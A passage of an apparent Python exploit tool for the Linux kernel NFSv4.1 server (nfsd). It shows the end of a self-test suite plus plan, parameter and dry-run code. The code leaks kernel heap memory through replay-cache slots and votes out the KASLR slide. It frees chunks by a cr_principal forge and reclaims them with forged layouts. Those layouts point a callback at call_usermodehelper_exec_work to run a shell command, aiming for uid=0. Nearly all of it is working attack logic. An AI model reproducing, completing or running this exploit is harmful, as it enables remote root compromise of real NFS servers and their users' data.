    verbad = verify_arm_from_blob(wbad.blob(0x6C0), 0x6C0, 0xDE0, pred)
    s.all([(verbad["visible"] and not verbad["all_match"] and
            verbad["datalen"] is False,
            "verify_arm_from_blob: a tampered record is caught"),
           (not verbad["replayable"], "the tampered record is not replayable")])
    succ5 = {i: w.succ_of(i) for i in w.perm}
    offs5 = chain_from_succ(succ5, w.idx_at(0xDE0), 0xDE0)
    pw, tw = find_writer(succ5, offs5, 0xDE0)
    s.all([(sorted(offs5.values()) == [SLOT_STRIDE * i for i in range(SLOTS_PER_PAGE)],
            "chain_from_succ labels all 42 slots 0x000..0xF60 from one calibration"),
           (pw is not None and offs5[pw] == 0xD80 and succ5[pw] == tw
            and offs5[tw] == 0xDE0, "find_writer returns the 0xD80 writer of 0xDE0"),
           (find_writer(succ5, {k: v for k, v in offs5.items() if k != w.idx_at(0xDE0)},
                        0xDE0) == (None, None),
            "find_writer refuses an uncalibrated chain"),
           (find_writer(succ5, offs5, 0x720)[0] is not None,
            "find_writer works for any mid-page offset")])

    print("[5] page view, classifier lattice and target acquisition")
    w.put_group_info(w.page_base + C64 * 20, 10, freed=True)
    w.write(w.page_base + C64 * 26, b"victim-foreign-data".ljust(C64, b"!"))
    w.put_conn(w.page_base + C64 * 25, 0xFFFF888100200000, 0xFFFF888100300000)
    view = PageView(w.blob(), next_page_off(0x6C0), w.page_base, [v0, v1])
    s.all([(view.kind(10) == "group_info" and view.gi(10) == ("live", v0, 0),
            "chunk 10 holds the victim's live 14-gid group_info of slot 0"),
           (view.kind(20) == "freed" and view.gi(20)[0] == "freed",
            "a freed group_info (freepointer at +0x20) is 'freed'"),
           (view.kind(26) == "foreign" and view.kind(5) == "zero",
            "foreign / zero classification"),
           (view.kind(28) == "absent", "absent past the 28 visible chunks"),
           (view.kind(25) == "conn" and view.conn(25)["singleton"],
            "conn: singleton xpt_users 0x1e0"),
           (view.conn(25)["xpt_off"] == XPT_USERS_OFF, "conn xpt offset"),
           (view.conn(25)["pers"] == 0xFFFF888100300000 + SE_CONNS_OFF,
            "conn cn_persession == se_conns"),
           (C2.in_mod(view.conn(25)["cb"]), "conn cb in nfsd.ko"),
           (view.runs(3)[0] == list(range(10, 20)) and 20 not in view.runs(3)[1],
            "the 3+ run 10..19 is stopped by the freed chunk 20"),
           (view.index_of(w.page_base + C64 * 25) == 25 and
            view.at(w.page_base + C64 * 25) == view.chunk(25),
            "index_of/at round-trip an absolute chunk address")])
    w3 = synth_world(v0, succ_off=0x6C0)
    v3 = PageView(w3.blob(), next_page_off(0x6C0), w3.page_base, [v0])
    tg = pick_target(v3, v0)
    s.all([(tg is not None and tg["A"] == w3.page_base + C64 * w3.first_chunk,
            "A is the lowest chunk of the run"),
           (tg["S"] == tg["A"] + C64 and tg["T"] == tg["A"] + 2 * C64,
            "S=A+0x40, T=A+0x80"),
           (tg["run"][:3] == [w3.first_chunk, w3.first_chunk + 1,
                              w3.first_chunk + 2], "run indices ascend")])
    w4 = synth_world(v1, succ_off=0x6C0)
    v4 = PageView(w4.blob(), next_page_off(0x6C0), w4.page_base, [v0])
    s.all([(pick_target(v4, v0) is None,
            "the victim's own ident is required (another session's run ignored)"),
           (len(v3.runs(3, v0)) >= 1, "runs(3) finds the run"),
           (PageView(bytes(NEXT_PAGE_LEN), 0, 0x1000, [v0]).kind(0) == "zero",
            "an all-zero page classifies as zero")])

    print("[6] free planning and the reclaim state machine")
    a = w3.page_base + C64 * w3.first_chunk
    pairs = [(3, 11), (5, 8), (1, 9), (7, 12)]
    plan = plan_forge_pairs(pairs, [a + 0x80, a + 0x40, a])
    s.all([([p["name"] for p in plan] == ["T", "S", "A"],
            "plan names T,S,A in descending address order"),
           ([p["addr"] for p in plan] == [a + 0x80, a + 0x40, a],
            "the highest address gets the lowest destination index"),
           ([p["dst_idx"] for p in plan] == sorted(p["dst_idx"] for p in plan),
            "destination indices ascend with the free order"),
           (len({p["src_idx"] for p in plan} | {p["dst_idx"] for p in plan}) == 6,
            "the three pairs are disjoint"),
           (reclaim_order(plan) == ["A", "S", "T"],
            "LIFO allocation (= OPEN) order is A,S,T")])
    s.raises(ValueError, lambda: plan_forge_pairs(pairs, [a, a, a + 0x80]),
             "duplicate target address rejected")
    s.raises(ValueError, lambda: plan_forge_pairs(pairs[:2], [a, a + 0x40, a + 0x80]),
             "fewer than 3 pairs rejected")
    t3 = dict(A=a, S=a + C64, T=a + 2 * C64)
    want = synth_layouts(w3, dict(t3, xp=0xFFFF888100200000, ses=0xFFFF888100300000))
    v3b = lambda: PageView(w3.blob(), next_page_off(0x6C0), w3.page_base, [v0])
    s.ck(repair_actions(t3, v3b(), want, set()) == [], "clean window -> no action")
    w3.write(a + C64, bytes(C64))
    s.ck(repair_actions(t3, v3b(), want, set())[0]["open"] == "S",
         "a zeroed S -> kfree(S) + OPEN(layout_S)")
    w3.write(a, bytes(C64))
    s.ck("abort" in repair_actions(t3, v3b(), want, {a})[0],
         "an address already freed -> abort (never free twice)")
    w3.put_conn(a, 0xFFFF888100200000, 0xFFFF888100300000)
    s.ck("conn" in repair_actions(t3, v3b(), want, set())[0]["abort"],
         "A came back as a conn -> abort, never kfree again")
    w3.put_group_info(w3.page_base + C64 * (w3.first_chunk + 2), 2)
    s.ck(any("abort" in x for x in repair_actions(t3, v3b(), want, set())),
         "a live group_info at T -> abort (dangling reference)")
    s.ck("abort" in repair_actions(t3, v3b(), want, set(), max_repairs=0)[-1],
         "repair budget 0 -> abort")

    print("[7] own-slot free (CORRECTION 5) and the double-free guard")
    s.all([(free_route("S", "group_info") == "own" and free_route("T", "group_info") == "own",
            "S/T holding a live group_info are freed through their own slot"),
           (free_route("A", "group_info") == "forge",
            "A never uses the own-slot route (it is a conn)"),
           (free_route("A", "conn") == "forge" and free_route("S", "conn") == "forge",
            "a conn chunk always needs the cr_principal forge"),
           (free_route("S", "group_info", "forge") == "forge"
            and free_route("A", "group_info", "own") == "forge",
            "the route parameter overrides the default")])
    w7 = synth_world(v0, succ_off=0x6C0)
    a7 = w7.page_base + C64 * w7.first_chunk
    v7 = lambda: PageView(w7.blob(0x6C0), next_page_off(0x6C0), w7.page_base, [v0])
    cs = chain_stub()
    cs.succ, cs.offsets = {0: 1}, {0: 0x600, 1: 0x660}
    cs.last_blob, cs.last_view = w7.blob(0x6C0), v7()
    cs.ident, cs.idents = v0, [v0]
    cs.ident_sid = {v0.tag: b"V" * 16}
    g7 = v7().gi_at(a7)
    idx7 = g7[2]
    cs.seqid = {(b"V" * 16, idx7): 2}          # priming left sl_seqid = 1
    owner = cs.slot_of_chunk(a7)
    s.all([(owner is not None and owner[0] == b"V" * 16 and owner[2] == idx7,
            "slot_of_chunk maps a chunk to (session, ident, slot)"),
           (owner[1] is v0 and g7[:2] == ("live", v0),
            "slot_of_chunk keeps the identity (unique per victim)")])
    cs.own_slot_free("S", a7, b"V" * 16, v0, idx7)
    call = cs.cn.calls[-1]
    s.all([(call["cachethis"] == 0,
            "own-slot free stores with cachethis=0 (no OOB copy)"),
           (call["seqid"] == 2,
            "own-slot free uses sl_seqid+1 (the bookkeeping stores it)"),
           (call["slot"] == idx7 and call["label"] == "free_own",
            "own-slot free targets the owner slot and is labelled"),
           (a7 in cs.freed, "the freed chunk is recorded (double-free guard)")])
    s.raises(C2.Refuse, lambda: cs.own_slot_free("S", a7, b"V" * 16, v0, idx7),
             "a second free of the same chunk is refused (double free)")
    cs2 = chain_stub()
    cs2.succ, cs2.offsets = {0: 1}, {0: 0x600, 1: 0x660}
    cs2.last_blob, cs2.last_view = w7.blob(0x6C0), v7()
    cs2.ident, cs2.idents = v0, [v0]
    idx_arm = v7().gi_at(a7 + C64)[2]
    cs2.armed = dict(sid=b"V" * 16, t=idx_arm, w=0, status=0, seqid=0)
    s.raises(C2.Refuse, lambda: cs2.own_slot_free("S", a7 + C64, b"V" * 16, v0, idx_arm),
             "the armed slot itself is never stored on (cred is GROUP_INFO)")
    cs3 = chain_stub()
    cs3.last_view = PageView(bytes(NEXT_PAGE_LEN), 0, w7.page_base, [v0])
    cs3.idents = [v0]
    s.raises(C2.Refuse, lambda: cs3.own_slot_free("S", a7, b"V" * 16, v0, 3),
             "ours_live-only: a chunk that is not a live group_info is refused")
    s.all([(free_route("S", "zero") == "forge" and free_route("S", "foreign") == "forge",
            "a chunk that is not a live group_info falls back to the forge"),
           (next_seqid({}, b"V" * 16, 0) == 1,
            "an unseen slot starts at seqid 1 (sl_seqid 0)"),
           (next_seqid({(b"V" * 16, 0): 2}, b"V" * 16, 0) == 2,
            "next_seqid returns sl_seqid+1, exactly what priming left")])

    print("[8] conn landing, both forms (CORRECTION 6)")
    s.all([(conn_cap(8) == 220 and conn_cap(4) == 140 and conn_cap(8, 20, 3) == 220,
            "temp-conn cap = (threads+3)*20"),
           (temp_conn_ok(0) and temp_conn_ok(219) and not temp_conn_ok(220),
            "temp-conn cap boundary"),
           (prune_targets([b"a", b"b", b"c"], b"b") == [b"a", b"c"],
            "prune destroys every session except the one that owns A"),
           (prune_targets([], b"x") == [], "nothing to prune"),
           (land_plan("fresh", 62)["order"] == ("fresh",),
            "land_mode fresh: only the proven form"),
           (land_plan("onesock", 62)["order"] == ("onesock",),
            "land_mode onesock: CREATE_SESSION(1) on one socket"),
           (land_plan("both", 62)["order"] == ("fresh", "onesock"),
            "land_mode both: fresh first, then one socket"),
           (land_plan("fresh", 500)["max_sockets"] == 220,
            "the attempts are clamped by the temp-conn cap")])
    s.raises(C2.Refuse, lambda: land_plan("nope", 10), "unknown land_mode refused")

    print("[9] lease policy (CORRECTION 7)")
    now = 1000.0
    s.all([(keeper_due(None, now, 50), "no renewal yet -> due"),
           (not keeper_due(now, now + 49, 50), "49 s later -> not due"),
           (keeper_due(now, now + 50, 50), "50 s later -> due"),
           (make_params("h").renew_period <= 60 and make_params("h").renew_period > 0,
            "renew_period default is within (0, 60]"),
           (make_params("h").armed_budget <= 90,
            "the armed budget stays under the 90 s lease")])
    cs4 = chain_stub()
    cs4.armed = dict(sid=b"V" * 16, w=0, t=1, status=0, seqid=MARKSEQ, t_off=0x6C0)
    cs4.armed_at = time.time()
    cs4.last_renew = time.time() - 100
    cs4.succ_off, cs4.slot_page = 0x6C0, 0xFFFF888100000000
    cs4.idents, cs4.ident = [v0], v0
    cs4.gate_budget()
    s.all([(cs4.cn.labels() == ["renew"] or cs4.cn.labels() == ["replay"],
            "gate_budget renews the armed window with ONE replay"),
           (all(c["cachethis"] == 1 and c["seqid"] == MARKSEQ for c in cs4.cn.calls),
            "the renewal is a replay of the armed seqid with cachethis=1"),
           ("store" not in cs4.cn.labels(),
            "the renewal never uses a store (that is the #PF path)"),
           (cs4.renewals == 1, "renewals counted")])
    cs5 = chain_stub()
    cs5.armed = dict(sid=b"V" * 16, w=0, t=1, status=0, seqid=MARKSEQ, t_off=0x6C0)
    cs5.armed_at = time.time() - 120
    s.raises(C2.Refuse, lambda: cs5.gate_budget(),
             "an exhausted armed budget aborts before the next step")
    wz = synth_world(v0, succ_off=0x6C0)
    wz.arm(wz.idx_at(pred_of(0x6C0)), [disarm_tag()])
    ds = wz.slot(wz.idx_at(0x6C0))
    s.all([(ds["gi"] == 0 and ds["uid"] == 0xFFFFFFFE and ds["datalen"] == 0,
            "disarm tag: gi=0, uid/gid 0xfffffffe, datalen 0"),
           (not slot_ok_for_replay(ds), "the disarmed record is not replayable")])
    cs7 = chain_stub()
    cs7.succ, cs7.offsets = {0: 1, 2: 3}, {0: 0x000, 1: 0x060, 2: 0x0C0, 3: 0x120}
    cs7.armed = dict(sid=b"V" * 16, w=2, t=3, status=0, seqid=MARKSEQ, t_off=0x120)
    cs7.armed_log = [dict(sid=b"V" * 16, w=0, t=1), dict(sid=b"V" * 16, w=2, t=3)]
    left = cs7.disarm_all(quiet=True)
    dtz = [parse_slot_bytes(succ_view(64, c["tag"])) for c in cs7.cn.calls]
    s.all([(left == 0 and cs7.armed_log == [] and len(cs7.cn.calls) == 2,
            "disarm_all disarms EVERY armed slot, not just the last"),
           (all(d["gi"] == 0 and d["uid"] == 0xFFFFFFFE and d["datalen"] == 0
                for d in dtz), "each disarm store leaves gi=0/uid=-2/datalen=0"),
           (all(c["label"] == "disarm" for c in cs7.cn.calls),
            "the disarm stores are labelled")])
    cs8 = chain_stub(status=C2.E_FALSE_RETRY)
    cs8.succ, cs8.offsets = {0: 1}, {0: 0x000, 1: 0x060}
    cs8.armed, cs8.armed_log = None, [dict(sid=b"V" * 16, w=0, t=1)]
    s.all([(cs8.disarm_all(quiet=True) == 1 and len(cs8.armed_log) == 1,
            "a failed disarm keeps the slot on the 'still armed' list")])
    cs6 = chain_stub()
    cs6.armed = dict(sid=b"V" * 16, w=0, t=1, status=0, seqid=MARKSEQ, t_off=0x6C0)
    cs6.armed_at = time.time()
    cs6.last_renew = time.time()
    cs6.gate_budget()
    s.ck(cs6.cn.calls == [], "gate_budget does nothing while the lease is fresh")

    print("[10] P3 state machine: one-store, blob verdict, fallback")
    pageP = 0xFFFF888101000000
    wP = synth_world(v0, succ_off=0x6C0, page=pageP)
    succP = {i: wP.succ_of(i) for i in wP.perm}
    offsP = chain_from_succ(succP, wP.idx_at(0xDE0), 0xDE0)
    w_new, t_new = find_writer(succP, offsP, 0xDE0)
    w_old, t_old = find_writer(succP, offsP, 0x6C0)
    def _img(tags):
        im = synth_world(v0, succ_off=0x6C0, page=pageP)
        im.arm(w_new, tags)
        return im
    one_img = _img([build_arm_one(ARM_COPY)])
    two_img = _img([C2.build_arm(ARM_DATALEN), C2.build_short_tag()])
    win_one, win_two = one_img.blob(0x6C0), two_img.blob(0x6C0)
    win_new = two_img.blob(0xDE0)
    s.all([(w_new is not None and t_new is not None and
            w_old is not None and t_old is not None,
            "the P3 writers for 0x6c0 (anchor) and 0xde0 (target) are found"),
           (not verify_arm_from_blob(win_one, 0x6C0, 0xDE0,
                                     predict_plan([("o", build_arm_one(ARM_COPY))]))["replayable"],
            "the one-store record is not replayable in the blob"),
           (verify_arm_from_blob(win_two, 0x6C0, 0xDE0,
                                 predict_plan([("a1", C2.build_arm(ARM_DATALEN)),
                                               ("a2", C2.build_short_tag())]))["replayable"],
            "the two-store record is replayable in the blob")])

    def _p3(blobs, arm_mode):
        c = chain_stub()
        c.cn.blobs = blobs
        c.succ, c.offsets = succP, offsP
        c.succ_off = c.anchor_succ_off = 0x6C0
        c.win_base = pageP + 0x707
        c.armed = dict(sid=b"V" * 16, w=w_old, t=t_old, status=MARKSEQ,
                       seqid=MARKSEQ, t_off=0x6C0)
        c.idents, c.ident = [v0], v0
        c.ident_sid = {v0.tag: b"V" * 16}
        c.p = make_params("stub", arm_off=0xDE0, arm_mode=arm_mode)
        return c

    cs9 = _p3({"verify": [win_one, win_two], "replay": [win_new]}, "auto")
    s.all([(cs9.p3_arm() and cs9.armed["t"] == t_new and
            cs9.armed["t_off"] == 0xDE0,
            "P3 moves the anchor to ARM_OFF 0xde0"),
           (cs9.rd["phases"]["3"].get("fell_back") is not None,
            "P3 falls back when the one-store record is not replayable"),
           (len(cs9.cn.used("verify")) == 2,
            "P3 re-reads the blob after the fallback (2 verify replays)"),
           (all(c["cachethis"] == 1 and c["seqid"] == MARKSEQ
                for c in cs9.cn.used("verify")),
            "the verify replays reuse the previous anchor's armed seqid"),
           (cs9.succ_off == 0xDE0 and cs9.anchor_succ_off == 0xDE0,
            "succ_off is updated to the verified anchor"),
           (cs9.rd["phases"]["3"]["verified_from_blob"] is True,
            "the phase report records the blob verification")])
    cs10 = _p3({"verify": [win_two], "replay": [win_new]}, "one")
    s.all([(cs10.p3_arm() and cs10.armed["t"] == t_new,
            "the BLOB overrules the model when it shows a replayable record"),
           (cs10.rd["phases"]["3"].get("fell_back") is None,
            "no fallback when the blob already proves the one-store")])
    cs11 = _p3({"verify": [win_one], "replay": [win_new]}, "one")
    s.raises(C2.Refuse, cs11.p3_arm,
             "arm_mode one refuses to replay when the blob says not replayable")

    print("[11] slide vote, pass 1 only (CORRECTION 3)")
    s.all([(SLIDE_MIN_HITS == 10 and SLIDE_RATIO == 4,
            "slide thresholds: >= 10 hits, best >= 4*second"),
           (SLIDE_WIN == (S2.WIN_LO, S2.WIN_HI_BRIEF) ==
            (0xFFFFFFFF80000000, 0xFFFFFFFFC0000000),
            "the only window used is [0xffffffff80000000,0xffffffffc0000000)")])
    modblob = bytearray(NEXT_PAGE_LEN)
    KT = C2.KTEXT
    nmod = 0
    for i, an_ in enumerate(C2.ANCHORS):
        q = KT + 0x3E000000 + an_
        if 0xFFFFFFFFC0000000 <= q < 0xFFFFFFFFD0000000:
            struct.pack_into("<Q", modblob, 0x40 * (i + 2), q)
            nmod += 1
    strict, sinfo = vote_slide_strict(bytes(modblob))
    loose = S2.vote_slide2(bytes(modblob))
    s.all([(nmod >= 4, "built a blob with %d module-range anchor words" % nmod),
           (strict is None, "module pointers never vote under pass 1"),
           (loose == 0x3E000000,
            "the default two-pass scan false-accepts 0x3e000000 (the 1.9% bug)"),
           (sinfo["window"] == SLIDE_WIN, "the info records the pass-1 window")])
    good = bytearray(NEXT_PAGE_LEN)
    seen_res, chosen = set(), []
    for off_ in sorted(S2.symset()):
        if off_ < 0x1000000 or off_ % S2.KSTEP in seen_res:
            continue
        seen_res.add(off_ % S2.KSTEP)
        chosen.append(off_)
        if len(chosen) == 14:
            break
    for i, off_ in enumerate(chosen):
        struct.pack_into("<Q", good, 0x40 * i, KT + 0x1000000 + off_)
    gslide, ginfo = vote_slide_strict(bytes(good))
    s.all([(gslide == 0x1000000, "a real core-text window still votes"),
           (ginfo["best_hits"] >= 10 and ginfo["how"].startswith("vote_slide2"),
            "the accepted vote reports its pass-1 statistics"),
           (assert_slide(0x1000000), "aligned slide accepted")])
    s.raises(C2.Refuse, lambda: assert_slide(None), "unknown slide refused")
    s.raises(C2.Refuse, lambda: assert_slide(0x22400001), "unaligned slide refused")
    uni, uinfo = vote_slide_strict([bytes(NEXT_PAGE_LEN), bytes(good)])
    s.all([(uni == 0x1000000 and "vote_union" in uinfo["how"],
            "the union vote also runs on pass 1 only")])

    print("[12] layouts, the 19-field preflight and the trigger model")
    w5 = synth_world(v0, succ_off=0x6C0, page=0xFFFF888100800000)
    xp, ses = 0xFFFF888100200000, 0xFFFF888100300000
    tgt5 = dict(A=w5.page_base + C64 * 10, S=w5.page_base + C64 * 11,
                T=w5.page_base + C64 * 12, xp=xp, ses=ses)
    w5.put_conn(tgt5["A"], xp, ses)
    want5 = synth_layouts(w5, tgt5, slide=0x22400000, nonce=7)
    raw_conn = w5.read(tgt5["A"], C64)
    checks = preflight(w5.read(tgt5["A"], C64), w5.read(tgt5["S"], C64),
                       w5.read(tgt5["T"], C64), tgt5["A"], tgt5["S"], tgt5["T"],
                       xp, 0x22400000, CMD,
                       dict(pers=q64(raw_conn, C2.CN_PERS),
                            persp=q64(raw_conn, C2.CN_PERS_PREV),
                            ses=q64(raw_conn, C2.CN_SES)))
    s.all([(len(checks) == PREFLIGHT_FIELDS == 19,
            "the preflight has exactly 19 fields"),
           (all(ok for _n, ok in checks), "all 19 fields pass on the forged triple"),
           (chunk_matches(w5.read(tgt5["A"], C64), want5["A"], "A")
            and chunk_matches(w5.read(tgt5["S"], C64), want5["S"], "S")
            and chunk_matches(w5.read(tgt5["T"], C64), want5["T"], "T"),
            "chunk_matches recognises all three layouts"),
           (C2.classify_chunk(want5["A"]) == "layout_A"
            and C2.classify_chunk(want5["T"]) == "layout_T",
            "chain2.classify_chunk agrees with our layouts"),
           (q64(want5["A"], C2.CN_CB) == C2.KTEXT + 0x22400000 + C2.CUMH_OFF,
            "layout_A callback = call_usermodehelper_exec_work(slide)"),
           (q64(want5["A"], C2.CN_NX) == q64(want5["A"], C2.CN_PR) == xp + XPT_USERS_OFF,
            "layout_A xpt_users links = the singleton head"),
           (q64(want5["A"], C2.CN_FLAGS) == 0, "layout_A complete/cn_flags = 0"),
           (q64(want5["S"], 0) == C2.KTEXT + 0x22400000 + C2.SH_OFF
            and q64(want5["S"], 8) == tgt5["T"]
            and q64(want5["S"], 0x10) == tgt5["T"] + 0x18,
            "layout_S path/argv/envp"),
           (q64(want5["S"], 0x20) == 0 and q64(want5["S"], 0x28) == 0
            and q64(want5["S"], 0x30) == 0, "layout_S init/cleanup/data = 0"),
           (q64(want5["T"], 0x08) == tgt5["T"] + 0x20
            and q64(want5["T"], 0x10) == tgt5["T"] + 0x24,
            "layout_T argv[1]/argv[2] use the measured 0x20/0x24 offsets"),
           (want5["T"][0x20:0x23] == b"-c\x00" and want5["T"][0x24:0x24 + len(CMD)] == CMD,
            "layout_T '-c' + command"),
           (C2.simulate_xpt_users([(tgt5["A"], w5.read(tgt5["A"], C64))],
                                  xp + XPT_USERS_OFF,
                                  tgt5["A"] + C2.CN_NX)["head_empty_after"],
            "call_xpt_users: singleton unlink then callback")])
    bad_a = bytearray(want5["A"])
    C2.put64(bad_a, C2.CN_CB, C2.KTEXT + 0x22400000 + 0x1234)
    bad_checks = preflight(bytes(bad_a), w5.read(tgt5["S"], C64),
                          w5.read(tgt5["T"], C64), tgt5["A"], tgt5["S"],
                          tgt5["T"], xp, 0x22400000, CMD)
    s.ck(not all(ok for _n, ok in bad_checks),
         "a wrong callback makes the preflight fail")
    bad_s = bytearray(want5["S"])
    C2.put32(bad_s, 0x18, 2)
    bad_checks2 = preflight(w5.read(tgt5["A"], C64), bytes(bad_s),
                           w5.read(tgt5["T"], C64), tgt5["A"], tgt5["S"],
                           tgt5["T"], xp, 0x22400000, CMD)
    s.ck(not all(ok for _n, ok in bad_checks2),
         "wait=UMH_WAIT_PROC makes the preflight fail")
    s.raises(C2.Refuse, lambda: assert_preflight(
        bytes(bad_a), w5.read(tgt5["S"], C64), w5.read(tgt5["T"], C64),
        tgt5["A"], tgt5["S"], tgt5["T"], xp, 0x22400000, CMD),
        "assert_preflight raises on a bad triple")
    s.raises(ValueError, lambda: layout_T(tgt5["T"], 0, b"x" * 28),
             "layout_T rejects a 28-byte command")

    print("[13] params, plans, dry-run")
    provs = {p for _n, _d, p, _s in PARAM_SPEC}
    s.all([(provs <= {"measured", "[MEASURE]", "model", "n/a"},
            "provenance values are constrained: %s" % sorted(provs)),
           (len([1 for _n, _d, p, _s in PARAM_SPEC if p == "[MEASURE]"]) >= 6,
            "every unmeasured value is tagged [MEASURE]"),
           (len([1 for _n, _d, p, _s in PARAM_SPEC if p == "measured"]) >= 20,
            "each measured default quotes why it is measured"),
           (len({n for n, _d, _p, _s in PARAM_SPEC}) == len(PARAM_SPEC),
            "parameter names are unique"),
           (make_params("h").arm_off == ARM_OFF_DEF == 0x6C0,
            "the default anchor is the measured 0x6c0"),
           (make_params("h", arm_off=ARM_OFF_ALT).arm_off == 0xDE0,
            "arm_off is a real parameter (0xde0 alternative)"),
           (make_params("h").free_route == "auto" and
            make_params("h").land_mode == "fresh",
            "free_route/land_mode defaults")])
    s.raises(TypeError, lambda: make_params("h", nope=1), "unknown parameter rejected")
    pl = plan_sequence(make_params("x", groom="gi"))
    s.all([(pl["rpcs"] > 1000, "the plan budgets the ~1800 discovery RPCs"),
           (any("own" in x[1].lower() and "slot" in x[1].lower()
                for x in pl["steps"]),
            "the plan frees S/T through their own slots"),
           (any("pass 1" in x[1] for x in pl["steps"]),
            "the plan votes the slide on pass 1 only"),
           (plan_sequence(make_params("x", groom="none"))["rpcs"] <= pl["rpcs"],
            "grooming adds RPCs")])
    s.all([(dry_run(None, None, quiet=True) == 0,
            "dry_run() on the synthetic 0x6c0 window returns 0"),
           (dry_run(None, None, quiet=True, succ_off=0xDE0) == 0,
            "dry_run() at 0xde0 returns 0"),
           (dry_run(None, None, quiet=True, succ_off=0xF60) == 2,
            "dry_run() refuses the unusable 0xF60 anchor")])

    print("\n[selftest] %d checks, %d failure(s)" % (s.n, len(s.bad)))
    for b in s.bad:
        print("  FAILED: %s" % b)
    return 0 if not s.bad else 1


# ---------------------------------------------------------------------------
# --plan / --params / --dry-run / main
# ---------------------------------------------------------------------------
SCENARIOS = {"no-groom": dict(groom="none"), "gi-groom": dict(groom="gi"),
             "conn-groom": dict(groom="conns"), "both": dict(groom="both")}


def plan_sequence(p):
    """The expected RPC sequence and budget for one adjacency/groom scenario."""
    n, v = p.victim_slots, p.vehicles
    gi = p.groom_gi_sessions * (1 + n) if p.groom in ("gi", "both") else 0
    cn = p.groom_conns if p.groom in ("conns", "both") else 0
    land = {"fresh": 3, "onesock": 1, "both": 4}[p.land_mode]
    steps = [
        ("P0", "EXCHANGE_ID + CREATE_SESSION(carrier, 4 slots, cached=%d)"
         % p.maxresp_cached, 2, "clientid, 0"),
        ("P0", "RECLAIM_COMPLETE + PUTROOTFH/LOOKUPs/GETFH + OPEN poll", 4,
         "0; grace 10013 -> 0"),
        ("P1", "CREATE_SESSION(victim, %d slots) + SEQ(i,1,ct=0) x %d + identity "
         "cred" % (n, n), 1 + n, "0, no OOB copy, uid_base=5000+100*i"),
        ("P1", "mark(w) = SEQ(w, sq+1, cachethis=1, tag=21B)", n, "10067"),
        ("P1", "probe(k) = SEQ(k, 0x00532700) x %d per mark" % n, n * n,
         "10076 marked / 10063 clean"),
        ("P2", "arm a MID-PAGE slot (one|two store, verified replayable)", 3,
         "sl_status 0xfa2a0000 or fall back"),
        ("P2", "replay(t) = SEQ(t, 0x00532700, cachethis=1) AUTH_NULL", 1,
         "11002 + 4096 B window"),
        ("P2", "base vote over the visible records (>= %d agreeing)"
         % p.anchor_min_votes, p.anchor_attempts, "win_base, else re-arm"),
        ("P3", "arm the slot at ARM_OFF %#x through writer ARM_OFF-0x60"
         % p.arm_off, 3, "record verified from the blob"),
        ("P4", "groom: %d BIND_CONN_TO_SESSION / %d group_info sessions"
         % (cn, p.groom_gi_sessions), cn + gi, "0"),
        ("P4", "re-leak + classify the watched page", p.target_attempts,
         ">=3 consecutive live group_infos of the victim"),
        ("P5", "slide vote, pass 1 only ([0xffffffff80000000,0xffffffffc0000000), "
         ">=%d hits, >=%dx second)" % (p.slide_min_hits, p.slide_ratio), 0,
         "slide, else abort before any free"),
        ("P6", "vehicles: CREATE_SESSION + prime + discover", v *
         (1 + p.vehicle_slots + p.vehicle_slots ** 2), "3+ disjoint pairs each"),
        ("P7", "kfree(A): forge cr_principal=A + DESTROY(vehicle)", 2, "freed"),
        ("P7", "land a conn on A (%s, cap %d temp conns)" % (p.land_mode,
         conn_cap(p.nfsd_threads, p.temp_conn_cap)), land + p.conn_land_attempts,
         "conn at A -> X identified"),
        ("P7", "free T,S through their OWN slots (ct=0, seqid=sl_seqid+1)", 2,
         "put_group_info 1->0, no OOB copy"),
        ("P7", "free A by cr_principal forge (descending order T,S,A)", 2,
         "LIFO -> OPEN order A,S,T"),
        ("P7", "OPEN(layout) spray", p.reclaim_opens,
         "chunk_matches(A/S/T) from the blob"),
        ("P8", "re-leak + repair (kfree only what is not ours_live)",
         p.reclaim_rounds, "0 actions"),
        ("P8", "19-field preflight from the blob, close(X) only, read the proof",
         5, "proof contains uid=0"),
        ("--", "renew the armed window by REPLAY every <=%.0f s" % p.renew_period,
         int(p.armed_budget / p.renew_period), "SEQUENCE, never a store"),
    ]
    return dict(steps=steps, rpcs=sum(x[2] for x in steps))


def print_plan(p):
    pl = plan_sequence(p)
    print("plan: scenario=%s arm_off=%#x arm_mode=%s land_mode=%s free_route=%s"
          % (p.groom, p.arm_off, p.arm_mode, p.land_mode, p.free_route))
    print("%-3s %-68s %6s  %s" % ("ph", "rpc", "count", "expected"))
    for ph, rpc, cnt, exp in pl["steps"]:
        print("%-3s %-68s %6s  %s" % (ph, rpc, cnt, exp))
    print("%-3s %-68s %6d" % ("", "TOTAL RPCs (upper bound)", pl["rpcs"]))
    print("arm geometry (CORRECTION 1):")
    print("  %-8s %-6s %-7s %-8s %-9s %s" % ("ARM_OFF", "writer", "records",
                                             "page+1@", "page+1 B", "usable"))
    for r in geometry_table():
        print("  %-8s %-6s %-7d %-8s %-9d %s"
              % ("%#06x" % r["arm_off"], "%#06x" % r["pred"], r["records"],
                 "%#06x" % r["next_page_off"], r["next_page_bytes"],
                 "yes" if r["arm_ok"] else "NO"))
    print("irreversible actions and their gates:")
    for g in ("free A (P7)      <- re-leak + conn/singleton/persession asserts",
              "free T,S (P7)    <- re-leak + ours_live + not already freed + "
              "never the armed slot",
              "repair kfree     <- re-leak + not a conn + not a group_info + not "
              "already freed",
              "close(X) (P8)    <- re-leak + the 19-field preflight",
              "replay(t) (P2)   <- sl_status == nfserr_replay_cache (model or blob)"):
        print("  %s" % g)
    return 0


def print_params(p):
    print("tunables (provenance: measured = quoted source, [MEASURE] = lab value, "
          "model = derived offline)")
    print("  %-18s %-22s %-11s %s" % ("name", "value", "provenance", "note"))
    for name, _default, prov, note in PARAM_SPEC:
        val = getattr(p, name)
        if isinstance(val, bytes):
            val = val.decode("latin1")
        elif name == "arm_off" and isinstance(val, int):
            val = "%#06x (%d)" % (val, val)
        print("  %-18s %-22r %-11s %s" % (name, val, prov, note))
    print("  %-18s %-22r %-11s %s" % ("host", p.host, "n/a", "target"))
    print("  %-18s %-22r %-11s %s" % ("port", p.port, "measured",
                                      "NFSv4.1 over TCP"))
    print("\narm geometry (what each anchor leaves visible):")
    for r in geometry_table():
        print("  ARM_OFF %#06x  writer %#06x  %2d records  next page at blob+%#05x"
              "  %4d B of page+1  %s"
              % (r["arm_off"], r["pred"], r["records"], r["next_page_off"],
                 r["next_page_bytes"], "usable" if r["arm_ok"] else "REJECTED"))
    return 0


def infer_identity(blob):
    """Best-effort identity recovery for --dry-run BLOB: uid_base from the
    lowest record uid, gid_base from the (record.gi, visible group_info) pairs
    that agree most often."""
    uids = []
    for j in range(SLOTS_PER_PAGE):
